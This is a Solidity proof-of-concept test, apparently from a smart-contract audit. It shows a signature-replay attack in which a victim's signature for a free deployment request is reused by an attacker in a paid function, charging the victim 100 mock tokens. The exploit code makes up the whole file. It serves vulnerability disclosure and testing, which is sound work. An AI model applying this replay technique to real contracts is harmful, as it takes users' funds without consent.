// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L00_r2 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xBEEF;
    address constant ATTACKER = address(0xA11CE);

    function _setup(address victim) private {
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup(victim);

        // Victim signs a deployment request intending the free
        // createProjectIDAndDeploymentRequestWithSig path.
        bytes32 pid = keccak256("fresh-project");
        string memory prop = "base64Proposal";
        string memory url = "https://server";
        bytes memory sig = _sign(VICTIM_PK, pid, prop, url);

        // Attacker replays the same signature into the paid
        // createAgentWithTokenWithSig path, charging the victim.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);

        assertEq(mockToken.balanceOf(victim), 900e18, "victim charged 100e18");
    }
}
